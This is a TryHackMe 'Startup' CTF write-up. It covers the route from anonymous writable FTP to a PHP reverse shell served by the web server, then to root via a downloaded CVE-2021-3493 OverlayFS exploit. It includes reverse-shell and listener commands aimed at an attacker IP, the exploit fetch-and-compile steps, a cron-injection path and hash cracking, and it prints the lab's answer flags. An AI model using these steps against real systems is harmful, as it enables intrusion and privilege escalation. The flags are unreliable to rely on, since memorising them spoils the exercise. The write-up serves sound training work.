---
tags:
  - CTF
  - TryHackMe
  - writeup
  - ftp-anonymous
  - php-reverse-shell
  - overlayfs
  - CVE-2021-3493
  - writable-ftp
  - web-shell-upload
  - linux-privesc
difficulty: Easy
platform: TryHackMe
date: 2026-04-08
status: Pwned ✅
flags:
  soup: love
  user: THM{03ce3d619b80ccbfb3b7fc81e46c0e79}
  root: THM{f963aaa6a430f210222158ae15c3d76d}
---

# Startup — TryHackMe

---

## Summary

Startup is a spice-themed easy box with anonymous FTP that maps directly to a web-accessible directory. The intended attack path involves uploading a PHP reverse shell through the writable FTP `/ftp` subdirectory, triggering it via the browser to land a shell as `www-data`, extracting credentials from a pcap file on disk, pivoting to user `lennie`, then exploiting a root-owned cron job that calls a lennie-writable script. In our engagement, the pcap file was 0 bytes (deployment issue), so we bypassed the lennie pivot entirely by exploiting CVE-2021-3493 (OverlayFS) to go straight from `www-data` to `root`.

---

## Flags

| Flag | Value |
|---|---|
| Secret soup recipe | `love` |
| user.txt | `THM{03ce3d619b80ccbfb3b7fc81e46c0e79}` |
| root.txt | `THM{f963aaa6a430f210222158ae15c3d76d}` |

---

## Enumeration

```
# /etc/hosts
<IP>    startup.thm
```

```bash
nmap -sC -sV -p- startup.thm
# PORT   STATE SERVICE VERSION
# 21/tcp open  ftp     vsftpd 3.0.3 (anonymous login allowed, writable /ftp dir)
# 22/tcp open  ssh     OpenSSH 7.2p2
# 80/tcp open  http    Apache httpd 2.4.18
```

FTP anonymous login reveals three items in the root: a writable `ftp/` directory, `important.jpg` (an Among Us meme), and `notice.txt`.

```bash
cat notice.txt
# "Whoever is leaving these damn Among Us memes in this share, it IS NOT FUNNY."
# Mentions user "Maya" as suspicious
```

Web server on port 80 shows a maintenance page. Directory brute-forcing reveals `/files/` which maps directly to the FTP root:

```
http://startup.thm/files/          → FTP root (important.jpg, notice.txt, ftp/)
http://startup.thm/files/ftp/      → writable FTP subdirectory
```

> [!tip] **FTP-to-Web Mapping**
> When you find anonymous FTP on a box that also runs a web server, always check if the FTP root is served by Apache/Nginx. Browse to `/files/`, `/ftp/`, `/upload/`, or `/pub/` and compare directory listings.

---

## Step 1 — PHP Reverse Shell Upload via FTP

The `/ftp` subdirectory has world-writable permissions (drwxrwxrwx), and it maps to `http://startup.thm/files/ftp/`. Upload a PHP reverse shell through anonymous FTP and trigger it via the browser.

```bash
# Copy and configure the pentestmonkey PHP reverse shell
cp /usr/share/webshells/php/php-reverse-shell.php shell.php
# Edit $ip to <ATTACKER_IP> and $port to 9999
nano shell.php
```

```bash
# Upload via FTP
ftp startup.thm
# login: anonymous / (blank password)
cd ftp
put shell.php
bye
```

```bash
# Start listener
nc -lvnp 9999
```

```bash
# Trigger the shell
curl http://startup.thm/files/ftp/shell.php
```

Caught a reverse shell as `www-data`. Stabilize:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z
stty raw -echo; fg
export TERM=xterm
```

> [!warning] **Always Verify Upload Execution**
> After uploading a web shell, confirm it's accessible before setting up your listener. A quick `curl -s http://target/files/ftp/ | grep shell` saves time if the upload landed in the wrong directory or was blocked.

---

## Step 2 — Soup Recipe (Flag 1)

```bash
cat /recipe.txt
# Someone asked what our main ingredient to our spice soup is today.
# I figured I can't keep it a secret forever and told him it was love.
```

Flag: `love`

---

## Step 3 — Local Enumeration

```bash
ls -la /
# Notable: /incidents/ directory contains suspicious.pcapng
```

```bash
ls -la /incidents/suspicious.pcapng
# -rwxr-xr-x  1 www-data www-data    0 Apr  9 04:16 suspicious.pcapng
# 0 bytes — deployment issue, file is empty
```

The pcap was the intended source of lennie's credentials but was 0 bytes on this instance. No tcpdump process running, no way to regenerate it.

Further enumeration:

```bash
ls -la /home/
# drwx------ 4 lennie lennie 4096 Nov 12  2020 lennie  (no read access as www-data)

uname -r
# 4.4.0-190-generic

cat /etc/lsb-release
# Ubuntu 16.04.7 LTS
```

LinPEAS confirmed: no writable cron jobs, no sudo privileges, standard SUID binaries (including `/usr/bin/pkexec`), no database configs, no stored credentials in web app files.

> [!note] **Always `ls -al` Before Exfiltrating**
> Check file size before spending time setting up transfers. A 0-byte pcap is a dead file, not worth pulling back to Wireshark.

---

## Step 4 — CVE-2021-3493: OverlayFS Privilege Escalation

Ubuntu 16.04 with kernel 4.4.0-190 is vulnerable to CVE-2021-3493, an OverlayFS privilege escalation. The bug allows an unprivileged user to set SUID/capabilities on files within an overlay mount inside a user namespace, then execute them outside the namespace with root privileges.

No gcc on the target, so compile on the attacker box and upload via the same writable FTP directory.

**On attacker (Kali):**

```bash
wget https://raw.githubusercontent.com/briskets/CVE-2021-3493/main/exploit.c -O ovlexp.c
gcc -static -o ovlexp ovlexp.c
```

```bash
# Upload via FTP
ftp startup.thm
# anonymous login
cd ftp
put ovlexp
bye
```

**On target:**

```bash
cp /var/www/html/files/ftp/ovlexp /tmp/ovlexp
chmod +x /tmp/ovlexp
/tmp/ovlexp
```

```bash
id
# uid=0(root) gid=0(root) groups=0(root),33(www-data)
```

```bash
cat /root/root.txt
# THM{f963aaa6a430f210222158ae15c3d76d}

cat /home/lennie/user.txt
# THM{03ce3d619b80ccbfb3b7fc81e46c0e79}
```

---

## Intended Path (Not Taken)

With a working pcap, the intended privilege escalation chain was:

1. **pcap → lennie creds**: `suspicious.pcapng` contains a captured shell session where lennie's password is typed in plaintext
2. **SSH as lennie**: Use recovered password to SSH in
3. **Writable script called by root cron**: `/home/lennie/scripts/planner.sh` is root-owned, runs on a cron, and calls `/etc/print.sh`
4. **lennie owns `/etc/print.sh`**: Inject a reverse shell → root executes it via cron

```bash
cat /home/lennie/scripts/planner.sh
# #!/bin/bash
# echo $LIST > /home/lennie/scripts/startup_list.txt
# /etc/print.sh

ls -la /etc/print.sh
# -rwx------ 1 lennie lennie 25 Nov 12  2020 /etc/print.sh

cat /etc/print.sh
# #!/bin/bash
# echo "Done!"
```

Post-root, we attempted to crack lennie's SHA-512 hash against rockyou.txt using hashcat on an RTX 4090. Rockyou was exhausted in 88 seconds with no match, confirming the pcap was the only viable path to lennie's credentials.

---

## Attack Chain Summary

**Actual path (off-road):**

```
Port 21 FTP anonymous login → writable /ftp subdirectory
→ Port 80 /files/ maps to FTP root
→ Upload PHP reverse shell to /ftp/
→ Trigger via http://startup.thm/files/ftp/shell.php
→ www-data shell
→ /recipe.txt → soup secret (love)
→ CVE-2021-3493 OverlayFS → root
→ /home/lennie/user.txt + /root/root.txt
```

**Intended path:**

```
FTP anonymous → PHP reverse shell → www-data
→ /incidents/suspicious.pcapng → lennie password
→ SSH as lennie → user.txt
→ /etc/print.sh (lennie-writable, called by root cron)
→ Inject reverse shell → root → root.txt
```

---

## Dead Ends

| Approach | Why It Failed |
|---|---|
| suspicious.pcapng analysis | File was 0 bytes due to THM deployment issue; no tcpdump process running to regenerate |
| PwnKit (CVE-2021-4034) via compiled C binary | pkexec returned "SHELL variable not found in /etc/shells" |
| PwnKit via Python os.execve | gconv module loaded but pwnkit.so had glibc version mismatch (compiled on newer Kali, target runs Ubuntu 16.04) |
| Brute-force lennie SSH/su via rockyou | SHA-512 hash exhausted full rockyou wordlist in 88s with no match |
| LinPEAS full scan | No writable cron jobs, no sudo privs, no stored credentials, no non-standard SUID binaries |

---

## Key Concepts

**FTP-to-Web Shell Upload**

When anonymous FTP allows writes and the FTP root is web-accessible, it creates a direct code execution path. The web server interprets uploaded PHP files, so placing a reverse shell in the writable directory and browsing to it triggers execution as the web server user. This is a classic "untraditional means" scenario: FTP itself isn't the vulnerability, and the web server isn't the vulnerability. The combination of both creates the attack surface.

**CVE-2021-3493: OverlayFS User Namespace Exploit**

OverlayFS on Linux kernels before 5.11 (Ubuntu-specific patches affected 14.04 through 20.10) fails to properly check permissions when performing copy-up operations within user namespaces. An unprivileged user can create an overlay mount inside a user namespace, set SUID on a file within the overlay, and the capability survives when accessed from outside the namespace. This gives instant root from any unprivileged shell on affected kernels. It's one of the most reliable Linux privesc exploits for Ubuntu systems in this kernel range.

**Cross-Compilation for Target Environments**

When the target lacks a compiler, building exploits on the attacker machine and uploading them is standard practice. Using `gcc -static` avoids dynamic library version mismatches between the attacker and target systems. When static compilation isn't possible (as with shared library exploits like PwnKit's gconv module), glibc version differences between the build and target environment will cause failures.

**Writable Script Chain Privilege Escalation**

The intended root path demonstrates a classic pattern: a root-owned cron job executes a script, which in turn calls another script owned by a lower-privileged user. The lower-privileged user modifies their writable script to inject a payload, and root's cron job executes it. This is why file ownership auditing on anything called by root cron jobs is critical.

---

## Tools Used

| Tool | Purpose |
|---|---|
| `nmap` | Port scanning and service enumeration |
| `ftp` | Anonymous FTP access, file upload |
| `gobuster` | Web directory brute-forcing |
| `php-reverse-shell` | Pentestmonkey PHP reverse shell |
| `nc` (netcat) | Reverse shell listener |
| `linpeas` | Automated Linux privilege escalation enumeration |
| `CVE-2021-3493 exploit` | OverlayFS user namespace privilege escalation |
| `hashcat` | Password hash cracking (SHA-512, mode 1800) |
| `curl` | Web shell trigger and directory verification |

---

## Lessons Learned

1. **Always check file sizes before committing to an exfiltration plan.** A quick `ls -al` on the pcap would have saved time setting up transfer methods. Zero-byte files on THM boxes usually indicate deployment issues, not empty captures.

2. **When the intended path breaks, kernel exploits are your friend.** Knowing the target OS and kernel version opens up reliable public exploits. Ubuntu 16.04 on kernel 4.4.x has multiple well-documented privesc paths. Keep a mental catalog of kernel-to-exploit mappings for common distros.

3. **Static compilation avoids target environment headaches.** The PwnKit shared library failed due to glibc mismatch between Kali and Ubuntu 16.04. The OverlayFS exploit compiled with `-static` worked immediately. Default to static builds when cross-compiling for unknown targets.

4. **Writable FTP directories paired with web servers are instant shells.** This pattern appears frequently in CTFs and real-world misconfigurations. Any time you see anonymous FTP with write access, immediately check if the directory is web-accessible.

5. **Password-not-in-rockyou is a design choice.** When a room puts credentials in a pcap instead of making them brute-forceable, that's intentional. Recognizing when brute force is a dead end (vs. when you need a bigger wordlist) saves time.

---

*TryHackMe — Startup | Pwned*
